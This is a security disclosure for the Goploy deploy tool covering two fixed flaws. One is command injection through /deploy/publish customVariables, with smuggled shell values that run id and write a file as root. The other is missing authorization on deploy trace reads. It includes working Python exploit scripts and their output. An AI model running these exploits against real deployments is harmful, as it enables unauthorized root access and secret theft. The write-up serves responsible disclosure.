https://github.com/zhenorzz/goploy

## Finding 1: Deploy-only member runs shell commands on the Goploy host through customVariables in /deploy/publish

## Disclosure

 - 23 Dec 2026 - reported through a GitHub private security advisory https://github.com/zhenorzz/goploy/security/advisories/GHSA-whj5-h722-pc3p
 - 24 Dec 2026 02:35 UTC - fixed on `master` in commit [464306b0](https://github.com/zhenorzz/goploy/commit/464306b0) ("fix(deploy): validate publish customVariables against stored project definitions"), released in v1.20.2 at 02:47 UTC
 - 24 Dec 2026 02:49 UTC - advisory closed by the maintainer without a comment, not published, no CVE
 - 30 Dec 2026 - disclosed

### Version

Tested on v1.20.1 (commit `2849df55`), official Dockerfile, MySQL 8.0. Fixed in v1.20.2.

## Summary

Goploy lets an administrator attach custom variables to a project's deploy scripts (for example `TARGET`, type list, allowed values `staging,production`). A user who may deploy the project chooses the value in the publish dialog. The `/deploy/publish` endpoint takes the whole `customVariables` array from the request body, replaces the project's stored variables with it, and pastes each value into the bash script text with a plain string replacement. The list restriction exists only in the web UI. A user with the built-in `member` role, which can deploy assigned projects but cannot edit scripts, open the terminal, add cron jobs or manage servers, can therefore run arbitrary shell commands on the Goploy host as the Goploy process user (root in the official Docker image). The request can also name a variable the project never defined, so any project whose local script contains a `${...}` expression (a common shell idiom) is affected even without custom variables.

## Details

Tested on tag v1.20.1 (commit 2849df55), official Dockerfile, MySQL 8.0.

`cmd/server/api/deploy/handler.go`, route registration: `/deploy/publish` requires only `DeployProject` (permission 61) plus `middleware.HasProjectPermission` (the project is assigned to the user). Editing scripts is `/project/edit` with `EditProject` (permission 48). The default `member` role has permissions 57, 59, 60, 61, 67 (ShowDeployPage, GetBindDeployList, DeployDetail, DeployProject, FileCompare) and no `EditProject`, no terminal, cron, server or process permissions.

`Publish` decodes `CustomVariables []model.ProjectScriptCustomVariable` from the body and passes it to `projectDeploy`, which does:

```go
if len(customVariables) > 0 {
    project.Script.CustomVariables = customVariables
} else {
    project.Script.CustomVariables = []model.ProjectScriptCustomVariable{}
}
```

No comparison with the stored variable names, types or list values takes place. `internal/model/project.go`:

```go
func (p Project) ReplaceCustomVars(script string) string {
    for _, variable := range p.Script.CustomVariables {
        key := fmt.Sprintf("${%s}", variable.Name)
        script = strings.Replace(script, key, variable.Value, -1)
    }
    return script
}
```

`cmd/server/task/deploy/local_script_stage.go` (`runLocalScript`, stages `afterPull` and `deployFinish`) builds `scriptText` with `ReplaceCustomVars` and runs it with bash on the Goploy host. The list restriction is applied only in `web/src/views/deploy/index.vue` (an `el-select` filled from the stored list).

`cmd/server/task/deploy/server_stage.go` applies the same replacement to the `afterDeploy` script that runs on the target servers over SSH. That path was not exercised in this test (no target server was configured).

Precondition: the attacker is a namespace member with `DeployProject` who is assigned to at least one project whose local `afterPull` or `deployFinish` script contains a custom variable or any `${NAME}` text left after Goploy's built-in variables are replaced. Projects with deploy review enabled route publish to the review queue and were not tested.

## Steps To Reproduce

1. Create a working directory and the official Goploy Dockerfile (copied from `docker/Dockerfile` of tag v1.20.1, it downloads the v1.20.1 release binary):

```bash
mkdir goploy-poc && cd goploy-poc
```

```bash
cat > Dockerfile <<'EOF'
# Goploy multi-arch Docker image (linux/amd64, linux/arm64)
# Database schema is initialized automatically on first startup (see database/sqlite/goploy.sql and database/mysql/goploy.sql).
FROM alpine:3.21

LABEL maintainer="zhenorzz@gmail.com" \
      org.opencontainers.image.source="https://github.com/zhenorzz/goploy"

ARG GOPLOY_VER=v1.20.1
ARG TARGETARCH=amd64
ARG ALPINE_MIRROR=""

ENV GOPLOY_VER=${GOPLOY_VER} \
    TZ=UTC

RUN set -eux; \
    if [ -n "${ALPINE_MIRROR}" ]; then \
      sed -i "s|dl-cdn.alpinelinux.org|${ALPINE_MIRROR}|g" /etc/apk/repositories; \
    fi; \
    apk add --no-cache \
      openssh-client \
      ca-certificates \
      sshpass \
      bash \
      git \
      rsync \
      tzdata \
      curl; \
    git config --global pull.rebase false; \
    mkdir -p /opt/goploy/repository; \
    case "${TARGETARCH}" in \
      amd64) BIN_NAME="goploy" ;; \
      arm64) BIN_NAME="goploy_arm64" ;; \
      *) echo "Unsupported TARGETARCH: ${TARGETARCH}" >&2; exit 1 ;; \
    esac; \
    curl -fsSL --retry 3 --retry-delay 2 \
      "https://github.com/zhenorzz/goploy/releases/download/${GOPLOY_VER}/${BIN_NAME}" \
      -o /opt/goploy/goploy; \
    chmod 0755 /opt/goploy/goploy

EXPOSE 80

VOLUME ["/opt/goploy/repository"]

WORKDIR /opt/goploy

ENTRYPOINT ["/opt/goploy/goploy", "--asset-dir=/opt/goploy/repository"]
EOF
```

2. Create the compose file (MySQL 8.0, the layout from the project's Docker README, port bound to 127.0.0.1):

```bash
cat > compose.yml <<'EOF'
services:
  mysql:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: labpass123
      MYSQL_DATABASE: goploy
    healthcheck:
      test: ["CMD", "mysqladmin", "ping", "-h", "localhost", "-plabpass123"]
      interval: 5s
      timeout: 5s
      retries: 30
  goploy:
    build:
      context: .
      args:
        GOPLOY_VER: v1.20.1
    depends_on:
      mysql:
        condition: service_healthy
    ports:
      - "127.0.0.1:18080:80"
    environment:
      DB_HOST: mysql
      DB_PORT: "3306"
      DB_USER: root
      DB_USER_PASSWORD: labpass123
      DB_NAME: goploy
EOF
```

3. Start it and confirm the version:

```bash
docker compose -p goploy-poc up -d --build
sleep 10
docker compose -p goploy-poc exec goploy /opt/goploy/goploy --version
```

Output:

```
1.20.1
```

4. Create the HTTP helper used by every script below:

```bash
cat > lib.py <<'EOF'
import json, os, urllib.request
BASE = os.environ.get("GOPLOY", "http://goploy:80")
class S:
    def __init__(self): self.ck = ""
    def __call__(self, m, p, b=None):
        r = urllib.request.Request(BASE + p, method=m,
            data=json.dumps(b).encode() if b is not None else None,
            headers={"Content-Type": "application/json", "G-N-ID": "1", "Cookie": self.ck})
        x = urllib.request.urlopen(r, timeout=20)
        c = x.headers.get("Set-Cookie")
        if c: self.ck = c.split(";")[0]
        return json.loads(x.read())
def login(acct, pw, newpw=None):
    s = S(); b = {"account": acct, "password": pw}
    if newpw: b["newPassword"] = newpw
    r = s("POST", "/user/login", b)
    if r["code"] != 0 and newpw:  # password already changed on an earlier run
        r = s("POST", "/user/login", {"account": acct, "password": newpw})
    assert r["code"] == 0, r
    return s
EOF
```

5. Create the setup script. The administrator creates two users with the built-in role `member` (role id 2) in the default namespace, the project `web` (assigned to alice, local after-pull script `echo "building for target ${TARGET}"`, custom variable `TARGET` of type list with the allowed values `staging,production`), the project `plain` (assigned to alice, script `echo "home is ${HOME}"`, no custom variable) and the project `payroll` (assigned to nobody, its script prints a canary secret):

```bash
cat > setup.py <<'EOF'
# admin creates two "member" users and three projects. Idempotent enough for one run.
import json
from lib import login
A = login("admin", "admin!@#", "Admin!@#123")
ids = {}
for n in ("alice", "bob"):
    r = A("POST", "/user/add", {"account": n, "password": "Start!@#1", "name": n, "superManager": 0})
    print("add user", n, "->", r["code"], r["message"]); ids[n] = r["data"]["id"]
r = A("POST", "/namespace/addUser", {"namespaceId": 1, "userIds": list(ids.values()), "roleId": 2})
print("add alice,bob to namespace 1 with role 2 (member) ->", r["code"], r["message"])
def proj(name, after_pull, cvars, users):
    sc = {"afterPull": {"mode": "bash", "content": after_pull}, "afterDeploy": {"mode": "", "content": ""},
          "deployFinish": {"mode": "", "content": ""}, "customVariables": cvars}
    r = A("POST", "/project/add", {"name": name, "repoType": "empty", "url": "", "path": "/srv/" + name,
          "environment": 1, "branch": "-", "script": sc, "transferType": "rsync", "transferOption": "-a",
          "serverIds": [], "userIds": users})
    print("add project", name, "->", r["code"], r["message"])
proj("web", 'echo "building for target ${TARGET}"\n',
     [{"name": "TARGET", "value": "staging,production", "type": "list"}], [ids["alice"]])
proj("plain", 'echo "home is ${HOME}"\n', [], [ids["alice"]])
proj("payroll", 'echo "connecting with DB_PASSWORD=payroll-canary-s3cret"; echo "payroll deployed"\n', [], [])
for p in A("GET", "/project/getList")["data"]["list"]:
    print("project", p["id"], p["name"])
EOF
```

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/setup.py
```

Output:

```
add user alice -> 0 
add user bob -> 0 
add alice,bob to namespace 1 with role 2 (member) -> 0 
add project web -> 0 
add project plain -> 0 
add project payroll -> 0 
project 3 payroll
project 2 plain
project 1 web
```

6. Log alice and bob in once so they set their passwords (Goploy requires a password change on first login):

```bash
cat > members.py <<'EOF'
from lib import login
for n in ("alice", "bob"):
    login(n, "Start!@#1", n.title() + "!@#123")
print("alice and bob logged in once and set their passwords")
EOF
```

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/members.py
```

Output:

```
alice and bob logged in once and set their passwords
```

7. Create the exploit script. alice (built-in `member` role) first tries three actions her role does not allow (edit a project, add a cron job, list servers), then deploys `web` with an allowed value (control), then with a crafted `TARGET` value, then deploys `plain` without variables (control) and with an undefined variable `HOME` supplied in the request:

```bash
cat > f1_cmdi.py <<'EOF'
# Attacker: alice, built-in "member" role, assigned to projects "web" and "plain" only.
import time
from lib import login
al = login("alice", "Alice!@#123")
print("alice permission ids:", sorted(al("GET", "/user/info")["data"]["namespace"]["permissionIds"]))
pl = {p["name"]: p["id"] for p in al("GET", "/deploy/getList")["data"]["list"]}
print("projects alice can deploy:", pl)
web, plain = pl["web"], pl["plain"]
r = al("PUT", "/project/edit", {"id": web, "name": "web"}); print("CONTROL alice /project/edit           ->", r["code"], r["message"])
r = al("POST", "/cron/add", {"serverId": 1, "expression": "* * * * *", "command": "id"}); print("CONTROL alice /cron/add              ->", r["code"], r["message"])
r = al("GET", "/server/getList"); print("CONTROL alice /server/getList         ->", r["code"], r["message"])
def deploy(label, pid, cvars):
    r = al("POST", "/deploy/publish", {"projectId": pid, "customVariables": cvars})
    if r["code"] != 0: print(label, "publish refused:", r["message"]); return
    tok = r["data"]["token"]
    for _ in range(20):
        time.sleep(1)
        ts = al("GET", "/deploy/getPublishTrace?lastPublishToken=" + tok)["data"]["list"]
        if any(t["type"] == 3 for t in ts): break
    for t in ts:
        if t["type"] == 3:
            d = al("GET", "/deploy/getPublishTraceDetail?id=%d" % t["id"])["data"]["detail"]
            print(label, "-> afterPull output:", repr(d))
deploy("CONTROL web TARGET=staging            ", web, [{"name": "TARGET", "type": "list", "value": "staging"}])
deploy("ATTACK  web TARGET=<injected>         ", web,
       [{"name": "TARGET", "type": "list", "value": 'x"; id; id > /tmp/goploy-poc-marker; hostname >> /tmp/goploy-poc-marker; echo "'}])
deploy("CONTROL plain, no variables           ", plain, [])
deploy("ATTACK  plain, undefined HOME supplied", plain, [{"name": "HOME", "type": "", "value": "$(id -un; cat /etc/hostname)"}])
EOF
```

8. Run it:

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/f1_cmdi.py
```

Output:

```
alice permission ids: [57, 59, 60, 61, 67]
projects alice can deploy: {'plain': 2, 'web': 1}
CONTROL alice /project/edit           -> 1 no permission
CONTROL alice /cron/add              -> 1 no permission
CONTROL alice /server/getList         -> 1 no permission
CONTROL web TARGET=staging             -> afterPull output: 'building for target staging\n'
ATTACK  web TARGET=<injected>          -> afterPull output: 'building for target x\nuid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)\n\n'
CONTROL plain, no variables            -> afterPull output: 'home is /root\n'
ATTACK  plain, undefined HOME supplied -> afterPull output: 'home is root\n20815dc15f5b\n'
```

9. Confirm the file alice wrote inside the Goploy container:

```bash
docker compose -p goploy-poc exec goploy sh -c 'ls -l /tmp/goploy-poc-marker; cat /tmp/goploy-poc-marker; hostname'
```

Output:

```
-rw-r--r--    1 root     root           151 Dec 23 18:02 /tmp/goploy-poc-marker
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
20815dc15f5b
20815dc15f5b
```

Observed: a user whose role cannot edit scripts, add cron jobs or open servers ran `id` and wrote a file as root on the Goploy host, by sending a value the project does not allow (`TARGET` is limited to `staging` and `production`) or a variable the project does not define (`HOME`). Expected: the server rejects a list value outside the configured list and any variable name the project does not define, and never interprets a variable value as shell syntax.

## Impact

A user who is only trusted to press "deploy" on an assigned project gains command execution on the Goploy host, as root in the official Docker image. That host holds `goploy.toml` (database credentials and the JWT signing key), the database, the repositories of every project, and the SSH credentials Goploy uses for every managed server, so the attacker can move from a deploy-only account to the servers of every namespace. The demonstrated effect is command execution and file write on the Goploy host; access to managed servers follows from the stored credentials but was not exercised here.

## Suggested fix

In `projectDeploy`, start from `project.Script.CustomVariables` as stored. For each request item, accept it only if a stored variable with the same name exists, ignore the request's `type`, and for list variables require the value to be one of the stored comma-separated options. Drop unknown names. Pass the values to the script as environment variables (or shell-quote them) instead of replacing text inside the script.

## CWE

CWE-78 (OS Command Injection), CWE-602 (Client-Side Enforcement of Server-Side Security)

## CVSS

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H (8.8 High)

## Finding 2: Member reads deploy output of projects not assigned to them through /deploy/getPublishTraceDetail

## Disclosure

 - 23 Dec 2026 - reported through a GitHub private security advisory https://github.com/zhenorzz/goploy/security/advisories/GHSA-mx5j-c5cr-q77g
 - 24 Dec 2026 02:25 UTC - fixed on `master` in commit [cad6f9c3](https://github.com/zhenorzz/goploy/commit/cad6f9c3) ("fix(deploy): enforce project membership check on publish trace endpoints"), released in v1.20.2 at 02:47 UTC
 - 24 Dec 2026 02:49 UTC - advisory closed by the maintainer without a comment, not published, no CVE
 - 30 Dec 2026 - disclosed

### Version

Tested on v1.20.1 (commit `2849df55`), official Dockerfile, MySQL 8.0. Fixed in v1.20.2.

## Summary

In Goploy a user with the built-in `member` role sees and deploys only the projects assigned to them. `GET /deploy/getPublishTraceDetail?id=N` checks only that trace `N` belongs to a project in the caller's namespace, not that the project is assigned to the caller. Trace ids are sequential integers, so such a user can read the stored script output of every deployment of every project in the namespace, including projects they are not assigned to and whose history `GET /deploy/getPreview` refuses to show them.

## Details

Tested on tag v1.20.1 (commit 2849df55), official Dockerfile, MySQL 8.0.

`cmd/server/api/deploy/handler.go`:

```go
func (Deploy) GetPublishTraceDetail(gp *server.Goploy) server.Response {
    id, err := strconv.ParseInt(gp.URLQuery.Get("id"), 10, 64)
    ...
    detail, err := model.PublishTrace{ID: id, NamespaceID: gp.Namespace.ID}.GetDetailInNamespace()
```

`GetDetailInNamespace` (`internal/model/publish_trace.go`) joins `project` and filters only on `pt.id` and `p.namespace_id`. The route requires `DeployDetail` (permission 60), which the default `member` role has.

`GetPreview` in the same file, the deploy history list, applies the project check that is missing here (added in commit 9713283f, "enforce namespace and project authorization across handlers", part of v1.20.1):

```go
if _, ok := gp.Namespace.PermissionIDs[config.GetAllDeployList]; ok {
    ... GetNamespaceData() ...
} else if _, err := (model.Project{ID: reqData.ProjectID, NamespaceID: gp.Namespace.ID, UserID: gp.UserInfo.ID}).GetUserProjectData(); err != nil {
    return response.JSON{Code: response.Deny, Message: "no permission"}
}
```

`/deploy/getPublishTrace` and `/deploy/getPublishProgress` have the same namespace-only check, but they take the publish token (a random UUID), so they were not counted as a separate issue. `/deploy/resetState` also checks only the namespace (by code reading, not tested).

## Steps To Reproduce

Run steps 1 to 6 of Finding 1 first (Dockerfile, compose file, start, `lib.py`, `setup.py`, `members.py`). The setup creates bob, a built-in `member` with no project assigned, and the project `payroll`, assigned to nobody, whose deploy script prints a canary secret.

7. Create the scripts for this case. The administrator deploys `payroll` (assigned to nobody). bob (built-in `member` role, no project assigned) first runs the three requests the UI uses (project list, deploy history, publish) as controls, then walks the sequential trace ids of `/deploy/getPublishTraceDetail`. A third user, carol, a `member` of a second namespace, asks for the same trace id as a namespace-scope control:

```bash
cat > f2_admin_deploy.py <<'EOF'
# admin deploys the unassigned project "payroll" once
import time
from lib import login
A = login("admin", "Admin!@#123")
pay = {p["name"]: p["id"] for p in A("GET", "/project/getList")["data"]["list"]}["payroll"]
r = A("POST", "/deploy/publish", {"projectId": pay}); print("admin publish payroll ->", r["code"], r["message"]); time.sleep(4)
EOF
```

```bash
cat > f2_trace.py <<'EOF'
# Attacker: bob, built-in "member" role, assigned to NO project.
from lib import login
b = login("bob", "Bob!@#123")
print("bob permission ids:", sorted(b("GET", "/user/info")["data"]["namespace"]["permissionIds"]))
print("CONTROL bob /deploy/getList                   ->", b("GET", "/deploy/getList")["data"])
r = b("GET", "/deploy/getPreview?projectId=3&page=1&rows=10"); print("CONTROL bob /deploy/getPreview?projectId=3     ->", r["code"], r["message"])
r = b("POST", "/deploy/publish", {"projectId": 3}); print("CONTROL bob /deploy/publish projectId=3        ->", r["code"], r["message"])
for i in range(1, 40):
    r = b("GET", "/deploy/getPublishTraceDetail?id=%d" % i)
    if r["code"] != 0: print("bob /deploy/getPublishTraceDetail?id=%d ->" % i, r["code"], r["message"]); break
    if "payroll" in (r["data"]["detail"] or ""):
        print("ATTACK  bob /deploy/getPublishTraceDetail?id=%d ->" % i, r["code"], repr(r["data"]["detail"]))
EOF
```

```bash
cat > f2_carol_setup.py <<'EOF'
# admin creates a second namespace with one "member" user, carol (run once)
from lib import login
A = login("admin", "Admin!@#123")
r = A("POST", "/namespace/add", {"name": "other"}); print("add namespace other ->", r["code"], r["message"]); ns = r["data"]["id"]
r = A("POST", "/user/add", {"account": "carol", "password": "Start!@#1", "name": "carol", "superManager": 0}); cid = r["data"]["id"]
r = A("POST", "/namespace/addUser", {"namespaceId": ns, "userIds": [cid], "roleId": 2}); print("add carol to namespace", ns, "role member ->", r["code"], r["message"])
login("carol", "Start!@#1", "Carol!@#123")
EOF
```

```bash
cat > f2_carol.py <<'EOF'
# CONTROL: carol, "member" in the second namespace only, asks for a payroll trace id printed by f2_trace.py
import sys, json, urllib.request
from lib import login, BASE
tid = sys.argv[1]
c = login("carol", "Carol!@#123")
for ns in ("2", "1"):
    req = urllib.request.Request(BASE + "/deploy/getPublishTraceDetail?id=" + tid, headers={"G-N-ID": ns, "Cookie": c.ck})
    print("CONTROL carol getPublishTraceDetail?id=%s with G-N-ID %s ->" % (tid, ns), json.loads(urllib.request.urlopen(req, timeout=20).read()))
EOF
```

8. Administrator deploys `payroll`:

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/f2_admin_deploy.py
```

Output:

```
admin publish payroll -> 0 
```

9. bob reads the deploy output:

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/f2_trace.py
```

Output (trace ids depend on how many deployments ran before; in this run four other deployments came first):

```
bob permission ids: [57, 59, 60, 61, 67]
CONTROL bob /deploy/getList                   -> {'list': []}
CONTROL bob /deploy/getPreview?projectId=3     -> 1 no permission
CONTROL bob /deploy/publish projectId=3        -> 2 no permission
ATTACK  bob /deploy/getPublishTraceDetail?id=19 -> 0 'connecting with DB_PASSWORD=payroll-canary-s3cret\npayroll deployed\n'
ATTACK  bob /deploy/getPublishTraceDetail?id=20 -> 0 'connecting with DB_PASSWORD=payroll-canary-s3cret\npayroll deployed\n'
bob /deploy/getPublishTraceDetail?id=21 -> 2 No deploy record
```

10. Namespace control with carol (use an id printed in step 9):

```bash
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/f2_carol_setup.py
docker run --rm --network goploy-poc_default -v "$PWD":/poc:ro python:3.12-alpine python /poc/f2_carol.py 19
```

Output:

```
add namespace other -> 0 
add carol to namespace 2 role member -> 0 
CONTROL carol getPublishTraceDetail?id=19 with G-N-ID 2 -> {'code': 2, 'message': 'No deploy record', 'data': None}
CONTROL carol getPublishTraceDetail?id=19 with G-N-ID 1 -> {'code': 10002, 'message': 'No available namespace', 'data': None}
```

Observed: bob sees no projects, is refused by `getPreview` and `publish` for `payroll`, but reads the full script output of every `payroll` deployment through `getPublishTraceDetail`. Expected: the same project-assignment check that `getPreview` applies. The namespace boundary itself holds (carol is refused).

## Impact

Any namespace member with the default `member` role can read the deploy output of every project in the namespace, including projects deliberately not assigned to them. Deploy output contains whatever the build and deploy scripts print, which in practice often includes build logs, internal hostnames and paths, and sometimes secrets echoed by scripts. Read-only; nothing can be modified. The demonstrated effect is disclosure of a canary string printed by another project's deploy script.

## Suggested fix

In `GetPublishTraceDetail`, load the trace's `project_id` and apply the same check as `GetPreview` and `HasProjectPermission`: allow if the caller has `GetAllDeployList` and the project is in the namespace, otherwise require `GetUserProjectData` for the caller. Apply the same check to `GetPublishTrace` and `GetPublishProgress` for defence in depth.

## CWE

CWE-862 (Missing Authorization), CWE-639 (Authorization Bypass Through User-Controlled Key)

## CVSS

CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N (4.3 Medium)
